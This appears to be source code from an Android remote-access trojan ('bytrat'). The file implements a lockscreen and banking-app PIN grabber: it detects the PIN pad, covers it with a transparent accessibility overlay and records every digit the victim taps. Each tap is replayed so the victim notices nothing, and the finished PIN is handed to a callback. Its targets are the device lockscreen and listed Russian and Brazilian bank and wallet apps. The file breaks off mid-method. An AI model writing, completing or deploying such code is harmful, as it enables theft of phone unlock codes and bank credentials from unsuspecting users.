package com.bytrat.core.pin

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.KeyguardManager
import android.content.Context
import android.graphics.Path
import android.graphics.PixelFormat
import android.graphics.Rect
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.os.Looper
import android.os.SystemClock
import android.util.Log
import android.view.Gravity
import android.view.MotionEvent
import android.view.ViewConfiguration
import android.view.WindowManager
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import android.widget.FrameLayout
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Overlay-based PIN grabber over the union-rect of the digit buttons.
 *
 * Captured digits are read from the live accessibility node under the finger, never from
 * a cached hit map: the keyguard repositions its pad between attempts and a stale map
 * reports the wrong digit (the tap itself would still land on the right key).
 *
 * Touches inside the union: the overlay holds ACTION_DOWN/UP as a tap and replays it as a
 * node click (or a synthetic tap as fallback). Once the finger passes the touch slop the
 * whole down→up path is replayed as a swipe, so the overlay no longer swallows the gesture
 * that reveals the keypad or opens the notification shade.
 *
 * The PIN buffer is aligned with the real PIN field length before every append (deletes,
 * shake-to-clear and new attempts refresh the field). It is flushed on Enter, after 1.4 s
 * of inactivity or when the session ends, and identical flushes within 8 s are dropped.
 */
class LockscreenPinGrabber {

    companion object {
        private const val TAG = "LockPinGrabber"

        private val LOCKSCREEN_PACKAGES = setOf(
            "com.android.systemui",
            "com.android.keyguard",
            "com.miui.keyguard",
            "com.miui.aod",
            "com.miui.securitycenter",
            "com.samsung.android.systemui",
            "com.samsung.android.app.aodservice",
            "com.huawei.android.launcher",
            "com.huawei.systemmanager",
            "com.oppo.lockscreen",
            "com.coloros.lockscreen",
            "com.realme.keyguard",
            "com.oneplus.security",
            "com.vivo.keyguard",
        )

        // Bank and crypto apps that suppress TYPE_VIEW_CLICKED — captured via overlay only.
        private val BANK_PACKAGES = setOf(
            "ru.sberbankmobile",
            "com.sberbank.android",
            "ru.vtb24.mobilebanking.android",
            "ru.alfabank.mobile.android",
            "com.idamob.tinkoff.android",
            "com.akbars.mobile",
            "ru.gazprombank.android",
            "ru.raiffeisennews.ru",
            "ru.mts.mtsbank",
            "ru.rosbank.android",
            "ru.otkritie.mobile",
            "com.nu.production",
            "com.itau",
            "br.com.bb.android",
            "br.com.gabba.Caixa",
            "com.bradesco",
            "com.santander.app",
            "br.com.bmg",
            "com.picpay",
            "com.mercadopago.wallet",
            "br.com.intermedium",
            "br.com.c6bank.app",
        )

        val MONITORED_PACKAGES: Set<String> = LOCKSCREEN_PACKAGES + BANK_PACKAGES

        /**
         * System dialogs on top of the current application (permission controller,
         * package installer, VPN consent) - DO NOT break the collection session.
         */
        private val TRANSIENT_PKGS = setOf(
            "android",
            "com.android.permissioncontroller",
            "com.google.android.permissioncontroller",
            "com.android.packageinstaller",
            "com.android.vpndialogs",
            "com.google.android.apps.safetyhub",
            "com.android.emergency",
            "com.android.phone",
            "com.android.dialer",
        )

        /** On-screen keyboards: the number row is not a pin pad, we never activate it. */
        private val IME_PKGS = setOf(
            "com.google.android.inputmethod.latin",
            "com.touchtype.swiftkey",
            "com.samsung.android.honeyboard",
            "ru.yandex.androidkeyboard",
            "com.baidu.input",
        )

        /** Launchers, browsers and system search - we do not scan the tree and do not put a pin overlay. */
        private val SKIP_SCAN_PKGS = setOf(
            "com.google.android.apps.nexuslauncher",
            "com.android.launcher",
            "com.android.launcher3",
            "com.miui.home",
            "com.sec.android.app.launcher",
            "com.huawei.android.launcher",
            "com.oppo.launcher",
            "com.bbk.launcher2",
            "com.google.android.googlequicksearchbox",
            "com.android.chrome",
            "org.mozilla.firefox",
            "com.opera.browser",
            "com.yandex.browser",
            "com.sec.android.app.sbrowser",
            "com.android.vending",
        )

        private val KEY_ID_TEMPLATES = listOf(
            "com.android.systemui:id/key%d",
            "com.android.keyguard:id/key%d",
            "com.samsung.android.systemui:id/key%d",
            "com.miui.keyguard:id/key%d",
            "com.miui.aod:id/key%d",
            "com.vivo.keyguard:id/key%d",
            "com.oppo.lockscreen:id/key%d",
            "com.coloros.lockscreen:id/key%d",
            "com.realme.keyguard:id/key%d",
            "com.oneplus.security:id/key%d",
        )

        /** PIN EditText of the keyguard; its length keeps the buffer aligned with the field. */
        private val PIN_FIELD_IDS = listOf(
            "com.android.systemui:id/pinEntry",
            "com.android.keyguard:id/pinEntry",
            "com.samsung.android.systemui:id/pinEntry",
            "com.miui.keyguard:id/pinEntry",
            "com.vivo.keyguard:id/pinEntry",
        )

        private val ENTER_IDS = listOf(
            "com.android.systemui:id/key_enter",
            "com.android.keyguard:id/key_enter",
            "com.samsung.android.systemui:id/key_enter",
            "com.miui.keyguard:id/key_enter",
            "com.vivo.keyguard:id/key_enter",
            "com.oppo.lockscreen:id/key_enter",
            "com.coloros.lockscreen:id/key_enter",
        )

        private const val PREFS             = "pin_grabber_cache"
        private const val SCAN_FAST_MS      = 120L
        private const val SCAN_STABLE_MS    = 700L
        private const val HIDE_DELAY_MS     = 800L
        private const val GESTURE_TAIL_MS   = 500L
        private const val RESTORE_GRACE_MS  = 150L
        private const val GESTURE_SAFETY_MS = 300L
        private const val HIDE_RECHECK_MS   = 2_500L
        private const val REBUILD_RETRY_MS  = 150L
        private const val PIN_IDLE_MS       = 1_400L
        private const val EMIT_DEDUPE_MS    = 4_000L
        private const val NEW_ATTEMPT_MS    = 700L
        private const val MAX_PIN_LEN       = 32
        private const val TAP_DEDUP_MS      = 30L
        private const val MIN_BUTTONS       = 9
        private const val MIN_DISTINCT      = 9
        private const val IDLE_SCAN_LIMIT   = 25
        private const val REBUILD_TOLERANCE = 20
        private const val STALE_SCAN_LIMIT  = 12
    }

    private var service: AccessibilityService? = null
    private var windowManager: WindowManager? = null
    private val mainHandler = Handler(Looper.getMainLooper())
    private var scanThread: HandlerThread? = null
    private var scanHandler: Handler? = null

    private var scanRunnable: Runnable? = null
    private var hideRunnable: Runnable? = null
    @Volatile private var isScanning    = false
    @Volatile private var padConfirmed  = false
    private var emptyScanStreak         = 0
    private var screenWidth             = 0
    private var screenHeight            = 0
    private var onPin: ((pkg: String, pin: String) -> Unit)? = null
    private var sessionStartCallback: (() -> Unit)? = null
    private var sessionEndCallback: (() -> Unit)?  = null
    private var currentPkg              = ""
    private var needsKeyguardCheck      = false

    private val pinDigits       = StringBuilder()
    private var flushRunnable: Runnable? = null
    private var lastDigitAt     = 0L
    private var lastDigitValue  = ""
    private var lastDigitUptime = 0L
    private var lastEmitPin     = ""
    private var lastEmitAt      = 0L

    private var shownButtons: List<Pair<Rect, String>>? = null
    private var pendingButtons: List<Pair<Rect, String>>? = null
    /** Single overlay window; non-null iff overlay is live (may be temporarily absent during gesture). */
    private var padView: PadView? = null

    private class Target(
        val node: AccessibilityNodeInfo,
        val digit: String?,
        val enter: Boolean,
    )

    private val rebuildRetry = Runnable {
        val pending = pendingButtons ?: return@Runnable
        pendingButtons = null
        if (isScanning) rebuildOverlay(pending)
    }

    fun attach(
        service: AccessibilityService,
        onPin: (String, String) -> Unit,
        onSessionEnd: (() -> Unit)? = null,
        onSessionStart: (() -> Unit)? = null,
    ) {
        this.service            = service
        this.onPin              = onPin
        this.sessionEndCallback = onSessionEnd
        this.sessionStartCallback = onSessionStart
        this.windowManager      = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager
        val m = service.resources.displayMetrics
        screenWidth  = m.widthPixels
        screenHeight = m.heightPixels
        if (scanThread == null) {
            val t = HandlerThread("pin-scan")
            t.start()
            scanThread  = t
            scanHandler = Handler(t.looper)
        }
    }

    fun detach() {
        isScanning = false
        stopScan()
        cancelHide()
        cancelFlush()
        mainHandler.removeCallbacksAndMessages(null)
        // Remove the overlay AFTER clearing the queue - otherwise posted removeOverlay
        // removeCallbacksAndMessages would be canceled and the window would remain on the screen.
        if (Looper.myLooper() == Looper.getMainLooper()) {
            removeOverlay()
        } else {
            val wm = windowManager
            val view = padView
            mainHandler.post {
                view?.let { v -> try { wm?.removeView(v) } catch (_: Exception) {} }
                padView = null
            }
        }
        scanHandler?.removeCallbacksAndMessages(null)
        scanThread?.quitSafely()
        scanThread   = null
        scanHandler  = null
        shownButtons = null
        pendingButtons = null
        pinDigits.setLength(0)
        service      = null
        windowManager = null
        onPin        = null
        sessionStartCallback = null
        sessionEndCallback = null
    }

    /** True while a session is collecting — the click-based PinGrabber must stay quiet. */
    fun isCapturing(): Boolean = isScanning

    fun onForegroundShown(pkg: String) {
        refreshMetrics()
        if (pkg.isBlank()) return
        if (pkg in TRANSIENT_PKGS || pkg in IME_PKGS || pkg == service?.packageName) {
            // System dialog, keyboard or custom overlay - we don’t break the session.
            Log.d(TAG, "transient/IME/own window pkg=$pkg — session kept ($currentPkg)")
            return
        }
        if (pkg in SKIP_SCAN_PKGS) {
            cancelHide()
            if (isScanning) {
                Log.i(TAG, "foreground switch $currentPkg -> $pkg (skipped pkg), ending previous session")
                commitHidden("foreground-skip")
            }
            return
        }

        // Only monitor lockscreen and bank packages — end any active session but don't start a new one.
        if (pkg !in MONITORED_PACKAGES) {
            cancelHide()
            if (isScanning) {
                Log.i(TAG, "foreground switch $currentPkg -> $pkg (unmonitored), ending previous session")
                commitHidden("foreground-unmonitored")
            }
            return
        }

        cancelHide()
        if (isScanning && currentPkg == pkg) {
            scheduleScan(0L)  // re-arm scanner if it went idle (IDLE_SCAN_LIMIT reached)
            return
        }
        if (isScanning) {
            Log.i(TAG, "foreground switch $currentPkg -> $pkg, ending previous session")
            commitHidden("foreground-switch")
        }
        val svc = service ?: return

        needsKeyguardCheck = pkg in LOCKSCREEN_PACKAGES
        currentPkg = pkg

        if (needsKeyguardCheck) {
            val km = svc.getSystemService(KeyguardManager::class.java)
            if (km?.isKeyguardLocked != true) {
                mainHandler.postDelayed({
                    if (!isScanning) {
                        val km2 = service?.getSystemService(KeyguardManager::class.java)
                        if (km2?.isKeyguardLocked == true) onForegroundShown(pkg)
                    }
                }, 400L)
                return
            }
        }

        Log.i(TAG, "capture session started: $pkg (keyguard=$needsKeyguardCheck)")
        isScanning      = true
        padConfirmed    = false
        emptyScanStreak = 0
        scanCount       = 0
        pinDigits.setLength(0)
        lastEmitPin = ""
        lastEmitAt  = 0L
        try { sessionStartCallback?.invoke() } catch (_: Throwable) {}

        // The keyguard moves the pad between presentations (clock size, notifications), so a
        // cached layout would capture the wrong digit. Banks keep their stable pad: cache is ok.
        if (!needsKeyguardCheck) {
            loadCachedLayout()?.let { cached ->
                mainHandler.post {
                    if (isScanning && padView == null) {
                        rebuildOverlay(cached)
                        Log.i(TAG, "overlay from cache: ${cached.size} buttons")
                    }
                }
            }
        }
        scheduleScan(0L)
    }

    /** The application package whose collection session is currently active. */
    fun sessionPackage(): String = currentPkg

    /**
     * TYPE_WINDOW_CONTENT_CHANGED from the active application: the pin pad could
     * appear without changing the window (navigation within the application). Let's wake up the scanner.
     */
    fun onContentChanged(pkg: String) {
        refreshMetrics()
        if (!isScanning || pkg != currentPkg) return
        emptyScanStreak = 0
        // Also runs after `padConfirmed`: the pad can move (keyboard) and the overlay must follow.
        scheduleScan(SCAN_FAST_MS)
    }

    /** Rotation or split-screen changes the metrics; the cached layout is bound to the old size. */
    private fun refreshMetrics() {
        val m = service?.resources?.displayMetrics ?: return
        if (m.widthPixels == screenWidth && m.heightPixels == screenHeight) return
        screenWidth = m.widthPixels
        screenHeight = m.heightPixels
        shownButtons = null
    }

    fun onForegroundHidden() {
        if (!isScanning) return

        // Lockscreen-specific: system sends TYPE_WINDOW_STATE_CHANGED for every transient
        // event (PIN field focus, keyboard, notifications) while keyguard is still locked.
        // Don't flicker the overlay — keep it up and schedule a single periodic recheck.
        if (needsKeyguardCheck) {
            val km = service?.getSystemService(KeyguardManager::class.java)
            if (km?.isKeyguardLocked == true) {
                Log.d(TAG, "hidden skipped — keyguard still locked")
                if (hideRunnable == null) {
                    val recheck = object : Runnable {
                        override fun run() {
                            hideRunnable = null
                            if (!isScanning) return
                            val km2 = service?.getSystemService(KeyguardManager::class.java)
                            if (km2?.isKeyguardLocked == false) {
                                commitHidden("hide-recheck")
                            } else if (isScanning && hideRunnable == null) {
                                hideRunnable = this
                                mainHandler.postDelayed(this, HIDE_RECHECK_MS)
                            }
                        }
                    }
                    hideRunnable = recheck
                    mainHandler.postDelayed(recheck, HIDE_RECHECK_MS)
                }
                return
            }
        }

        cancelHide()
        removeOverlay()
        shownButtons = null
        val r = Runnable { commitHidden("hidden") }
        hideRunnable = r
        mainHandler.postDelayed(r, HIDE_DELAY_MS)
    }

    private fun commitHidden(reason: String = "unspecified") {
        if (isScanning) {
            flushPin("session-end")
            Log.i(TAG, "capture session ended: $currentPkg reason=$reason")
        } else {
            Log.d(TAG, "commit without session reason=$reason")
        }
        isScanning = false
        stopScan()
        removeOverlay()
        shownButtons = null
        pendingButtons = null
        pinDigits.setLength(0)
        sessionEndCallback?.invoke()
    }

    private fun cancelHide() {
        hideRunnable?.let { mainHandler.removeCallbacks(it) }
        hideRunnable = null
    }

    private fun scheduleScan(delayMs: Long) {
        if (!isScanning) return
        val h = scanHandler ?: return
        scanRunnable?.let { h.removeCallbacks(it) }
        val r = Runnable { scanAndBuild() }
        scanRunnable = r
        h.postDelayed(r, delayMs)
    }

    private fun stopScan() {
        scanRunnable?.let { scanHandler?.removeCallbacks(it) }
        scanRunnable = null
    }

    // ── PIN buffer ────────────────────────────────────────────────────────────

    private fun recordDigit(digit: String) {
        val now = SystemClock.uptimeMillis()
        if (digit == lastDigitValue && now - lastDigitAt < TAP_DEDUP_MS) return
        lastDigitAt      = now
        lastDigitValue   = digit
        lastDigitUptime  = now
        pinDigits.append(digit)
        Log.d(TAG, "captured digit=$digit buffer=${pinDigits.length}")
        if (pinDigits.length >= MAX_PIN_LEN) {
            flushPin("max")
            return
        }
        cancelFlush()
        val r = Runnable { flushPin("idle") }
        flushRunnable = r
        mainHandler.postDelayed(r, PIN_IDLE_MS)
    }

    /**
     * Runs before appending a digit: the field length still reflects the previous state,
     * so a delete/short buffer is trimmed and a cleared field starts a new attempt.
     */
    private fun syncBeforeAppend(fieldLen: Int) {
        if (fieldLen < 0) return
        if (fieldLen == 0) {
            if (pinDigits.isNotEmpty() && SystemClock.uptimeMillis() - lastDigitUptime > NEW_ATTEMPT_MS) {
                pinDigits.setLength(0)
            }
            return
        }
        if (fieldLen < pinDigits.length) pinDigits.setLength(fieldLen)
    }

    private fun cancelFlush() {
        flushRunnable?.let { mainHandler.removeCallbacks(it) }
        flushRunnable = null
    }

    private fun flushPin(reason: String) {
        if (Looper.myLooper() != Looper.getMainLooper()) {
            mainHandler.post { flushPin(reason) }
            return
        }
        cancelFlush()
        val pin = pinDigits.toString()
        if (pin.length < 4) return
        pinDigits.setLength(0)
        val now = SystemClock.uptimeMillis()
        if (pin == lastEmitPin && now - lastEmitAt < EMIT_DEDUPE_MS) {
            Log.d(TAG, "duplicate pin dropped len=${pin.length} reason=$reason")
            return
        }
        lastEmitPin = pin
        lastEmitAt  = now
        Log.i(TAG, "pin flushed pkg=$currentPkg len=${pin.length} reason=$reason")
        try { onPin?.invoke(currentPkg, pin) } catch (_: Throwable) {}
    }

    // ── Layout cache ──────────────────────────────────────────────────────────

    private fun cacheKey() = "layout_v3_${screenWidth}x${screenHeight}_${currentPkg.replace('.', '_')}"

    private fun loadCachedLayout(): List<Pair<Rect, String>>? {
        val svc = service ?: return null
        val raw = try {
            val ctx = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N)
                svc.createDeviceProtectedStorageContext() else svc
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(cacheKey(), null)
        } catch (_: Throwable) { null } ?: return null
        val out = mutableListOf<Pair<Rect, String>>()
        try {
            for (entry in raw.split(";")) {
                val (digit, rectStr) = entry.split(":", limit = 2)
                val (l, t, r, b) = rectStr.split(",").map { it.toInt() }
                val rect = Rect(l, t, r, b)
                if (!rect.isEmpty) out.add(rect to digit)
            }
        } catch (_: Throwable) { return null }
        return out.takeIf { it.size >= MIN_BUTTONS }
    }

    private fun saveCachedLayout(buttons: List<Pair<Rect, String>>) {
        if (buttons.size < MIN_BUTTONS) return
        val svc = service ?: return
        val raw = buttons.joinToString(";") { (rect, digit) ->
            "$digit:${rect.left},${rect.top},${rect.right},${rect.bottom}"
        }
        try {
            val ctx = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N)
                svc.createDeviceProtectedStorageContext() else svc
            ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE)
                .edit().putString(cacheKey(), raw).apply()
        } catch (_: Throwable) {}
    }

    // ── Scanning (background thread) ──────────────────────────────────────────

    private fun scanAndBuild() {
        if (!isScanning) return
        val svc  = service ?: run { scheduleScan(SCAN_FAST_MS); return }
        val raw = mutableListOf<Pair<Rect, String>>()
        if (needsKeyguardCheck) {
            // The active window is authoritative: on the bouncer it is the shade that
            // owns the pad. Another window (stale keyguard, emergency dialer, IME) may
            // hold a different pad at different coordinates, so only fall back to the
            // window list (clock/emergency case) when the active root has no pad.
            val active = try { svc.rootInActiveWindow } catch (_: Throwable) { null }
            if (active != null) {
                try { collectPinButtons(active, raw) } catch (_: Throwable) {}
                try { active.recycle() } catch (_: Throwable) {}
            }
            if (raw.size < MIN_BUTTONS) {
                raw.clear()
                val wins = try { svc.windows } catch (_: Throwable) { emptyList() }
                for (w in wins) {
                    val t = try { w.type } catch (_: Throwable) { -1 }
                    if (t == AccessibilityWindowInfo.TYPE_INPUT_METHOD) continue
                    val r = try { w.root } catch (_: Throwable) { null } ?: continue
                    try { collectPinButtons(r, raw) } catch (_: Throwable) {}
                    try { r.recycle() } catch (_: Throwable) {}
                    if (raw.size >= MIN_BUTTONS) break
                }
                for (w in wins) { try { w.recycle() } catch (_: Throwable) {} }
            }
        }
        if (raw.isEmpty()) {
            val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null }
            if (root == null) { scheduleScan(SCAN_FAST_MS); return }
            try { collectPinButtons(root, raw) } finally { try { root.recycle() } catch (_: Throwable) {} }
        }
        // One rect per digit (key container wins over its inner TextView) and only the
        // dominant grid, so the clock digits of the lockscreen never become fake keys.
        val buttons = selectPadCluster(collapsePerDigit(raw))

        val distinctDigits = buttons.map { it.second }.toSet().size
        val padFound = buttons.size >= MIN_BUTTONS && distinctDigits >= MIN_DISTINCT

        if (padFound) {
            if (!padConfirmed) {
                Log.i(TAG, "pin-pad detected pkg=$currentPkg buttons=${buttons.size} distinct=$distinctDigits")
            }
            emptyScanStreak = 0
            padConfirmed    = true
            val snap = buttons.toList()
            mainHandler.post {
                if (!isScanning) return@post
                if (needsRebuild(snap)) {
                    rebuildOverlay(snap)
                    Log.i(TAG, "overlay rebuilt: ${snap.size} buttons")
                }
                if (needsRebuildForCache(snap)) saveCachedLayout(snap)
            }
        } else {
            emptyScanStreak++
            scanCount++
            if (needsKeyguardCheck && emptyScanStreak % 5 == 0) {
                val km = try { service?.getSystemService(KeyguardManager::class.java) } catch (_: Throwable) { null }
                if (km?.isKeyguardLocked == false) {
                    Log.i(TAG, "keyguard no longer locked — ending session")
                    mainHandler.post { commitHidden("keyguard-unlocked") }
                    return
                }
            }
            // Diagnostics every ~5 scans: you can see if the numbers were found at all
            // and how many clickable nodes are in the tree (bank vs lockscreen).
            if (emptyScanStreak % 5 == 1) {
                Log.d(TAG, "scan#$scanCount pkg=$currentPkg buttons=${buttons.size} " +
                    "distinct=$distinctDigits clickableNodes=$lastScanClickable digitNodes=$lastScanDigitNodes " +
                    "digits=${buttons.map { it.second }.toSet().sorted().joinToString("")}")
            }
            if (padConfirmed && shownButtons != null) {
                Log.i(TAG, "pin-pad lost pkg=$currentPkg (buttons=${buttons.size})")
                padConfirmed = false
                mainHandler.post {
                    removeOverlay(); shownButtons = null
                    // Bank PIN: pad disappeared after entry — end session now so the PIN fires
                    // immediately, not when the user leaves the app.
                    // Lockscreen (needsKeyguardCheck) keeps the session alive across transient hides.
                    if (!needsKeyguardCheck) commitHidden("pad-lost")
                }
                flushPin("pad-lost")
            } else if (!padConfirmed && shownButtons != null && emptyScanStreak >= STALE_SCAN_LIMIT) {
                mainHandler.post { removeOverlay(); shownButtons = null }
            }
            // Generic mode: there is no pinpad - we don’t turn the scanner forever, we wait
            // TYPE_WINDOW_CONTENT_CHANGED (onContentChanged will raise again).
            if (!needsKeyguardCheck && shownButtons == null && emptyScanStreak >= IDLE_SCAN_LIMIT) {
                Log.d(TAG, "no pin-pad after $emptyScanStreak scans pkg=$currentPkg — idle")
                return
            }
        }
        scheduleScan(if (padFound) SCAN_STABLE_MS else SCAN_FAST_MS)
    }

    private fun collapsePerDigit(list: List<Pair<Rect, String>>): List<Pair<Rect, String>> =
        list.groupBy { it.second }.mapNotNull { (digit, candidates) ->
            candidates.maxByOrNull { it.first.width().toLong() * it.first.height() }?.let { it.first to digit }
        }

    /** Keeps only digits with the dominant key size (drops clock digits, labels, headers). */
    private fun selectPadCluster(list: List<Pair<Rect, String>>): List<Pair<Rect, String>> {
        if (list.size < MIN_BUTTONS) return emptyList()
        val byArea = list.sortedBy { it.first.width().toLong() * it.first.height() }
        val ref = byArea[byArea.size / 2].first
        val minW = (ref.width() * 0.55f).toInt()
        val maxW = (ref.width() * 1.80f).toInt()
        val minH = (ref.height() * 0.55f).toInt()
        val maxH = (ref.height() * 1.80f).toInt()
        val filtered = list.filter { (rect, _) ->
            rect.width() in minW..maxW && rect.height() in minH..maxH
        }
        return if (filtered.map { it.second }.toSet().size >= MIN_DISTINCT) filtered else emptyList()
    }

    private fun needsRebuild(new: List<Pair<Rect, String>>): Boolean {
        val old = shownButtons ?: return true
        if (old.size != new.size) return true
        val oldMap = old.associate { it.second to it.first }
        for ((rect, digit) in new) {
            val o = oldMap[digit] ?: return true
            if (Math.abs(o.left   - rect.left)   > REBUILD_TOLERANCE ||
                Math.abs(o.top    - rect.top)     > REBUILD_TOLERANCE ||
                Math.abs(o.right  - rect.right)   > REBUILD_TOLERANCE ||
                Math.abs(o.bottom - rect.bottom)  > REBUILD_TOLERANCE) return true
        }
        return false
    }

    private fun needsRebuildForCache(new: List<Pair<Rect, String>>): Boolean {
        val cached = loadCachedLayout() ?: return true
        if (cached.size != new.size) return true
        val cMap = cached.associate { it.second to it.first }
        for ((rect, digit) in new) {
            val o = cMap[digit] ?: return true
            if (Math.abs(o.left   - rect.left)   > REBUILD_TOLERANCE ||
                Math.abs(o.top    - rect.top)     > REBUILD_TOLERANCE ||
                Math.abs(o.right  - rect.right)   > REBUILD_TOLERANCE ||
                Math.abs(o.bottom - rect.bottom)  > REBUILD_TOLERANCE) return true
        }
        return false
    }

    private var scanCount             = 0
    @Volatile private var lastScanClickable  = 0
    @Volatile private var lastScanDigitNodes = 0

    private fun collectPinButtons(root: AccessibilityNodeInfo, out: MutableList<Pair<Rect, String>>) {
        lastScanClickable = 0
        lastScanDigitNodes = 0
        val seen = mutableSetOf<Rect>()
        for (digit in 0..9) {
            for (tpl in KEY_ID_TEMPLATES) {
                val id = String.format(tpl, digit)
                val nodes = try { root.findAccessibilityNodeInfosByViewId(id) } catch (_: Throwable) { emptyList() }
                for (node in nodes) {
                    try {
                        if (node.isVisibleToUser) {
                            val b = Rect(); node.getBoundsInScreen(b)
                            if (!b.isEmpty && seen.add(Rect(b))) out.add(Rect(b) to digit.toString())
                        }
                    } finally { try { node.recycle() } catch (_: Throwable) {} }
                }
            }
        }
        if (out.size >= MIN_BUTTONS) return
        // Passage 1: classic - clickable nodes with numbers (OEM lockscreens).
        walkForDigits(root, out, seen, 0, clickableOnly = true)
        if (out.size < MIN_BUTTONS) {
            // Pass 2 (banks): Compose/custom views - number in non-clickable
            // node or in a child of a clickable container. Overlay forwards
            // taps on coordinates, so clickability is not required.
            Log.d(TAG, "clickable pass found ${out.size}, trying relaxed pass pkg=$currentPkg")
            walkForDigits(root, out, seen, 0, clickableOnly = false)
        }
    }

    private fun walkForDigits(
        node: AccessibilityNodeInfo?,
        out: MutableList<Pair<Rect, String>>,
        seen: MutableSet<Rect>,
        depth: Int,
        clickableOnly: Boolean,
    ) {
        if (node == null || depth > 12) return
        try {
            if (node.isVisibleToUser) {
                if (node.isClickable) lastScanClickable++
                if (!clickableOnly || node.isClickable) {
                    val b = Rect(); node.getBoundsInScreen(b)
                    val label = singleDigit(node.text?.toString())
                        ?: singleDigit(node.contentDescription?.toString())
                        ?: digitFromDescendants(node)
                    if (label != null) {
                        lastScanDigitNodes++
                        if (isReasonableBounds(b) && seen.add(Rect(b))) {
                            out.add(Rect(b) to label)
                        } else {
                            Log.d(TAG, "digit '$label' rejected by bounds=$b pkg=$currentPkg")
                        }
                    }
                }
            }
            for (i in 0 until node.childCount) {
                val child = node.getChild(i) ?: continue
                try { walkForDigits(child, out, seen, depth + 1, clickableOnly) } finally { try { child.recycle() } catch (_: Throwable) {} }
            }
        } catch (_: Throwable) {}
    }

    /** A number in direct descendants (up to 2 levels) is a clickable container with a TextView inside. */
    private fun digitFromDescendants(node: AccessibilityNodeInfo): String? {
        val found = mutableSetOf<String>()
        for (i in 0 until node.childCount.coerceAtMost(12)) {
            val c = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            try {
                var d = singleDigit(c.text?.toString())
                    ?: singleDigit(c.contentDescription?.toString())
                if (d == null) {
                    for (j in 0 until c.childCount.coerceAtMost(8)) {
                        val g = try { c.getChild(j) } catch (_: Throwable) { null } ?: continue
                        try {
                            val gd = singleDigit(g.text?.toString())
                                ?: singleDigit(g.contentDescription?.toString())
                            if (gd != null) d = gd
                        } finally { try { g.recycle() } catch (_: Throwable) {} }
                    }
                }
                if (d != null) found.add(d)
                if (found.size > 1) return null  // ambiguous - container of an entire string
            } finally {
                try { c.recycle() } catch (_: Throwable) {}
            }
        }
        return found.singleOrNull()
    }

    // Accepts "7", "2abvg", "2 abvg", "0 +" — first char digit, short label (<= 6 chars), no extra digits.
    private fun singleDigit(raw: String?): String? {
        val v = raw?.trim() ?: return null
        if (v.isEmpty() || v.length > 6 || v[0] !in '0'..'9') return null
        for (i in 1 until v.length) {
            val ch = v[i]
            if (ch.isDigit()) return null
            if (!ch.isLetter() && !ch.isWhitespace() && ch != '+') return null
        }
        return v[0].toString()
    }

    private fun isReasonableBounds(b: Rect): Boolean {
        if (b.isEmpty) return false
        val w = b.width(); val h = b.height()
        val minW = if (screenWidth  > 0) (screenWidth  * 0.06f).toInt() else 30
        val maxW = if (screenWidth  > 0) (screenWidth  * 0.50f).toInt() else 600
        val minH = if (screenHeight > 0) (screenHeight * 0.03f).toInt() else 30
        val maxH = if (screenHeight > 0) (screenHeight * 0.18f).toInt() else 400
        return w in minW..maxW && h in minH..maxH
    }

    // ── Overlay: ONE window over union-rect, hit-test inside ─────────────────

    private fun rebuildOverlay(buttons: List<Pair<Rect, String>>) {
        val current = padView
        if (current != null && current.busy) {
            // Removing the window mid-gesture makes InputDispatcher drop the event.
            pendingButtons = buttons
            mainHandler.removeCallbacks(rebuildRetry)
            mainHandler.postDelayed(rebuildRetry, REBUILD_RETRY_MS)
            return
        }
        pendingButtons = null
        removeOverlay()
        val svc = service ?: return
        val wm  = windowManager ?: return

        val union = Rect(buttons.first().first)
        buttons.forEach { union.union(it.first) }

        val params = WindowManager.LayoutParams(
            union.width(), union.height(),
            WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                    WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS,
            PixelFormat.TRANSLUCENT
        ).apply {
            gravity = Gravity.TOP or Gravity.START
            x = union.left
            y = union.top
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                layoutInDisplayCutoutMode =
                    WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
            }
        }

        val view = PadView(svc, union, buttons, params)
        try {
            wm.addView(view, params)
            padView = view
            shownButtons = buttons
        } catch (e: Exception) {
            Log.w(TAG, "addView failed: ${e.message}")
        }
    }

    private fun removeOverlay() {
        padView?.let { v ->
            try { windowManager?.removeView(v) } catch (_: Exception) {}
        }
        padView = null
    }

    /**
     * Single transparent window over the union-rect of all digit buttons.
     *
     * ACTION_DOWN..UP below the slop: tap, forwarded as a node click at the live node
     * under the finger. Above the slop: full swipe replay (removeView → gesture → re-add).
     */
    private inner class PadView(
        svc: AccessibilityService,
        private val origin: Rect,
        private val digits: List<Pair<Rect, String>>,
        private val params: WindowManager.LayoutParams,
    ) : FrameLayout(svc) {

        private val forwarding = AtomicBoolean(false)
        private val touchSlop = ViewConfiguration.get(context).scaledTouchSlop * 1.5f
        private var downX = 0f
        private var downY = 0f
        private var downAt = 0L
        private var moved = false
        private var touching = false
        private var hasDown = false
        private var readyAt = 0L

        val busy: Boolean get() = forwarding.get() || touching

        init { setBackgroundColor(android.graphics.Color.TRANSPARENT) }

        override fun onTouchEvent(ev: MotionEvent): Boolean {
            if (forwarding.get()) return true
            // The injected gesture is delivered with a delay; its tail can land
            // right after the window is restored and re-trigger forwarding.
            if (android.os.SystemClock.uptimeMillis() < readyAt) return true
            Log.d(TAG, "touch ${ev.actionMasked} moved=$moved x=${ev.rawX.toInt()} y=${ev.rawY.toInt()}")
            when (ev.actionMasked) {
                MotionEvent.ACTION_DOWN -> {
                    hasDown = true
                    downX = ev.rawX
                    downY = ev.rawY
                    downAt = ev.eventTime
                    moved = false
                    touching = true
                }
                MotionEvent.ACTION_MOVE -> {
                    if (hasDown && !moved) {
                        val dx = ev.rawX - downX
                        val dy = ev.rawY - downY
                        if (dx * dx + dy * dy > touchSlop * touchSlop) moved = true
                    }
                }
